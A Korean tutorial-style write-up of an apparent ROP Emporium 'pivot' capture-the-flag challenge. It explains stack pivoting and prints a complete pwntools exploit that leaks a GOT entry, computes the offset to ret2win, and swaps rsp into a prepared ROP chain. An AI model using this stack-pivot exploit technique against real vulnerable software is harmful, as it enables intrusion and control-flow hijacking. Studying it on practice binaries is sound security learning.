### 🍞 개념

---

### RSP → 스택 포인터 레지스터

지금 현재 스택의 꼭대기를 가리키는 주소를 들고 있음

### Stack Pivoting

오버플로우로 덮을 수 있는 공간이 너무 작아 긴 체인을 넣을 수 없을 때, `rsp`의 주소를 틀어서 다른 영역에 있는 체인으로 점프할 수 있음

<aside>
💡

#### 왜 꼭 rsp를 비틀어야 할까?

처음에는 그냥 RET에 pivot 영역을 덮으면 되는거 아닌가?라고 생각했다

하지만 ROP 가젯은 다 `ret` 명령어로 이루어져 있고 `ret` 명령어는 `rsp`를 8바이트씩 증가시키며 움직이기 때문에 정작 `rsp`가 움직이지 않았다면 체인은 실행되지 않는다

</aside>

### 🔎 코드 분석

---

바이너리만 주어지는 코드

<img width="1040" height="310" alt="image" src="https://github.com/user-attachments/assets/62508c72-1e18-4df6-8130-af69cccac263" />

ROP 쉽게 사용할 수 있어 보임

<img width="1120" height="346" alt="image" src="https://github.com/user-attachments/assets/e19be7d5-07be-471b-8327-a6bc890ea96a" />

실행하면 `libpivot` 라이브러리에서 `ret2win()` 함수를 실행하라고 나와있다.

<img width="1146" height="652" alt="image" src="https://github.com/user-attachments/assets/82b63cc7-53ba-45c0-a193-ebab0bf13b1b" />

`buf`는 32바이트 크기

```python
printf("The Old Gods kindly bestow upon you a place to pivot: %p\n",param_1);
```

`pivot`에 사용할 공간을 출력해준다

```python
  puts("Send a ROP chain now and it will land there");
  printf("> ");
  read(0,param_1,0x100);
  puts("Thank you!\n");
```

`pviot` 공간에 `0x100`만큼 ROP 체인을 담을 수 있다

```python
  puts("Now please send your stack smash");
  printf("> ");
  read(0,local_28,0x40);
```

이후 스택오버플로우 할 수 있게 코드가 주어지는데, 약간만 오버플로우를 할 수 있게 되어있다

### 🗡️ 익스플로잇

---

#### 1️⃣ `ret2win`을 실행할 수 있는 `rop` 가젯을 만들어 `pivot` 영역에 담는다

#### 2️⃣ 작은 오버플로우로 `rsp`를 `pivot` 영역으로 비튼다

`ret2win`을 실행할 수 있는 rop 가젯을 만들어서 `pivot` 공간에 넣고, `RET`을 `pivot` 으로 rsp를 트는 가젯으로 덮어야 한다.

## 1️⃣

먼저 `ret2win`을 실행하는 가젯을 만들어보자

`ret2win`은 함께 첨부된 `libpivot.so` 라이브러리에 있다

`pivot` 바이너리에 어떤 함수들의 plt가 존재하는지 확인해보자

<img width="682" height="820" alt="image" src="https://github.com/user-attachments/assets/4b67869c-ce75-4a46-8d99-6dd1d9b6b227" />

뭐가 되게 많은데 plt 중에서는 `foothold_function`이 라이브러리에서 만들어서 온 수상한 함수처럼 보인다

또 `usefulGadgets`가 되게 수상해보인다

<img width="960" height="394" alt="image" src="https://github.com/user-attachments/assets/7a305f42-fa3a-4d59-8a44-fda40e9bef8b" />

디스어셈블하면 사용하기 좋은 가젯들을 찾을 수 있다

`libpivot.so`의 함수 목록도 확인해보자

<img width="686" height="858" alt="image" src="https://github.com/user-attachments/assets/80003255-a031-4d54-a0fa-167c7fc6e085" />

에측처럼 `foothold_function`이 `libpivot` 내의 함수인 것을 알 수 있다

이를 이용하면 `ret2win`의 got를 구할 수 있다 (라이브러리 내 함수 사이의 오프셋은 항상 동일)

하지만 지금 plt만 있고, `foothold_function`이 실행되지 않았기 때문에 실행하여 resolve해줘야 한다

reslove하고 `ret2win`을 실행하기 위해 `usefulGadgets`를 다시 꼼꼼히 살펴보자

  <img width="960" height="394" alt="image" src="https://github.com/user-attachments/assets/61f32096-d322-456e-8743-7291bc6e517e" />

`pop rax`: 임의로 rax 세팅 가능

`mov rax [rax]:` rax의 값이 가리키는 주소를 rax에 담기 가능

`add rax, rbp`: rbp의 값을 rax에 더하기 가능 - rbp에 두 함수간의 오프셋이 들어있으면 됨

```python
payload = p64(foothold_plt) # got resolve
payload += p64(pop_rax)
payload += p64(foothold_got) # foothold got 테이블 주소
payload += p64(mov_rax_rax) # rax에 reslove된 got 값 들어감
```

`foothold`의 got 값을 구하는 것까지는 문제 없음

```python
payload += p64(pop_rbp) # rbp에 오프셋 저장
payload += p64(offset)
payload += p64(add_rax_rbp) # rax에 rbp 더해서 rax 값을 ret2win 실제 주소 값으로 변경
payload += p64(call_rax) # rax에 있는 주소 실행
```

다만 offset을 `rbp`에 저장해야 `add` 명령어를 이용해서 `ret2win`의 got를 구해줄 수 있고, `rax`에 저장되어 있는 `ret2win` 주소로 점프시켜줄 가젯도 필요함

`ROPgadget`로 구해보자

<img width="1128" height="822" alt="image" src="https://github.com/user-attachments/assets/b49fdc16-a334-4a91-8e97-6e21deb23319" />

`pop rbp`는 정말 많음 (`0x4007c8`)

<img width="1128" height="420" alt="image" src="https://github.com/user-attachments/assets/dab955c0-220c-441f-876a-7df90e9d570c" />

`call rax`도 있다 (`0x4006b0`)

가젯들을 싹 정리하자

```python
pop_rax = 0x4009bb
mov_rax_rax = 0x4009c0
pop_rbp = 0x4007c8
add_rax_rbp = 0x4009c4
call_rax = 0x4006b0
```

```python
from pwn import *

p = process("./pivot")
elf = ELF('./pivot')

lib = ELF("./libpivot.so")

foothold_plt = elf.plt['foothold_function']
foothold_got = elf.got['foothold_function'] # 아직 resolve 안 됨

# 라이브러리 내 오프셋
offset = lib.symbols['ret2win'] - lib.symbols['foothold_function']

pop_rax = 0x4009bb
mov_rax_rax = 0x4009c0
pop_rbp = 0x4007c8
add_rax_rbp = 0x4009c4
call_rax = 0x4006b0

p.recvuntil(b'pivot: ')
pivot = p.recvline()[:-1]

payload = p64(foothold_plt)
payload += p64(pop_rax)
payload += p64(foothold_got) # foothold got 주소
payload += p64(mov_rax_rax) # rax에 reslove된 got 값 들어감

payload += p64(pop_rbp) # rbp에 오프셋 저장
payload += p64(offset)
payload += p64(add_rax_rbp) # rax에 rbp 더해서 rax 값을 ret2win 실제 주소 값으로 변경
payload += p64(call_rax) # rax에 있는 주소 실행

p.sendafter(b'> ', payload)
```

## 2️⃣

작은 오버플로우로 `rsp`를 비틀자

아까 `usefulGadgets`에서 사용하지 않은 명령어 중 `xchg rsp, rax`라는 명령어가 있다

`xchg` 명령어는 `exchange`의 줄임말로 두 레지스터를 교환해주는 명령어다

이를 통해 `rsp`를 `pivot` 영역으로 비틀어줄 수 있을 것 같다

```python
xchg_rsp_rax = 0x4009bd

payload = b'A' * 0x28
payload += p64(pop_rax)
payload += p64(pivot)
payload += p64(xchg_rsp_rax)

p.sendafter(b'> ', payload)

p.interactive()
```

<img width="1364" height="1190" alt="image" src="https://github.com/user-attachments/assets/2b8be183-c85e-467f-901c-36bdb91ba1f6" />

```python
from pwn import *

p = process("./pivot")
elf = ELF('./pivot')

lib = ELF("./libpivot.so")

foothold_plt = elf.plt['foothold_function']
foothold_got = elf.got['foothold_function'] # 아직 resolve 안 됨

# 라이브러리 내 오프셋
offset = lib.symbols['ret2win'] - lib.symbols['foothold_function']

pop_rax = 0x4009bb
mov_rax_rax = 0x4009c0
pop_rbp = 0x4007c8
add_rax_rbp = 0x4009c4
call_rax = 0x4006b0

p.recvuntil(b'pivot: ')
pivot = int(p.recvline()[:-1], 16)

payload = p64(foothold_plt)
payload += p64(pop_rax)
payload += p64(foothold_got) # foothold got 주소
payload += p64(mov_rax_rax) # rax에 reslove된 got 값 들어감

payload += p64(pop_rbp) # rbp에 오프셋 저장
payload += p64(offset)
payload += p64(add_rax_rbp) # rax에 rbp 더해서 rax 값을 ret2win 실제 주소 값으로 변경
payload += p64(call_rax) # rax에 있는 주소 실행

p.sendafter(b'> ', payload)

xchg_rsp_rax = 0x4009bd

payload = b'A' * 0x28
payload += p64(pop_rax)
payload += p64(pivot)
payload += p64(xchg_rsp_rax)

p.sendafter(b'> ', payload)

p.interactive()
```
